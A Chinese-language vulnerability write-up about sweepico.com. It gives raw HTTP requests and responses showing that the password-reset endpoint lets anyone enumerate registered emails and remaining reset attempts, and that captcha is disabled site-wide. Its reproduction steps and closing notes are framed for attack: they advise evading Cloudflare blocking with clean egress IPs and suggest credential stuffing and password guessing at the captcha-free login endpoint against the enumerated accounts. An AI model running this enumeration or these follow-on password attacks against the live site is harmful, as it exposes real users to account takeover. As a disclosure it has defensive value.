# sweepico.com 找回密码未授权账号枚举（+ 全站 captcha 关闭）

## 一句话
POST /api/rest/password/request-restore/ 对邮箱是否注册返回两套可区分响应，零认证即可枚举平台注册邮箱，并回显该账号剩余重置尝试次数 tries_left；同时 /api/rest/app/init/ 显示 captcha.isEnabled=false，枚举结果可直接用于定向弱口令/撞库。

## 影响面
- 未授权账号枚举（邮箱维度）：批量产出「确认注册」账号名单。
- 情报泄露：data.key 泄露找回渠道（email），data.tries_left 泄露账号剩余重置额度。
- 放大器：全站验证码关闭 + 登录侧仅 ~2s bcrypt 延迟 + 登录错误体统一（存在/不存在同体）⇒ 枚举只能走本接口，但拿到名单后在登录口零验证码可无限次尝试，构成账号接管入口。
- 未验证：本次未实际爆破、未接管任何账号；限速策略未系统性测（仅按 ≤1 req/s 使用）。

## 请求 / 响应（原始样张）

### 1) 已注册邮箱
```
POST /api/rest/password/request-restore/ HTTP/2
Host: sweepico.com
Content-Type: application/json

{"contact":"<registered@example.com>"}
```
```
HTTP 200 (91B)
{"success":true,"message":"Message sent","data":{"key":"email","tries_left":2}}
```

### 2) 未注册邮箱
```
POST /api/rest/password/request-restore/ HTTP/2
Host: sweepico.com
Content-Type: application/json

{"contact":"nonexistent_zzz_12345@example.com"}
```
```
HTTP 200 (71B)
{"success":false,"message":"There is no account with this credentials"}
```

判据：HTTP 恒 200，靠 body 二分。已注册分支稳定含 `"success":true` + `data.key` + `data.tries_left`；未注册分支固定文案 `There is no account with this credentials`。字节数 91 vs 71 也可作为快速旁证。

### 3) 验证码配置
```
GET /api/rest/app/init/ HTTP/2
Host: sweepico.com
```
```
200 (36062B)
data.captcha = {"isEnabled":false,"isInternalEnabled":false,"url":null,"key":null,"internalKey":"<16位随机>"}
```
`isEnabled=false` ⇒ 登录、注册、找回密码全链都不下发验证码。

### 4) 登录口对照（说明为何不能拿登录口枚举）
```
POST /api/rest/auth/login/  (存在账号 + 错误口令)
→ {"success":false,"type":"login","message":"Invalid login or password"}
POST /api/rest/auth/login/  (不存在账号)
→ {"success":false,"type":"login","message":"Invalid login or password"}
单次耗时 1.8~5.6s（bcrypt 级延迟）
```
两态同体，登录口只能做口令攻击，不能做枚举。

## 复现步骤
1. 用自建账号邮箱打一次，确认 `success=true` 分支与 `data.tries_left` 出现（基线校准）。
2. 用随机不存在邮箱打一次，确认否定文案（阴性对照）。
3. 读取 /api/rest/app/init/ 的 `data.captcha.isEnabled`，确认无验证码。
4. 低速率（≤1 req/s）逐条判定候选邮箱，只记录阳性项。

## 注意
- 每条阳性请求都会真实触发一封重置邮件，别对同一账号连打（tries_left 会耗尽、可能触发锁定）。
- tries_left 实测初始为 2；若做口令攻击应改走登录接口，不要反复 request-restore。
- Cloudflare 前置：短时间大量请求会 403/挑战，换干净出口或显著降速。
- 本条目只证明枚举与 captcha 关闭，不含口令破解结果与账号接管证据。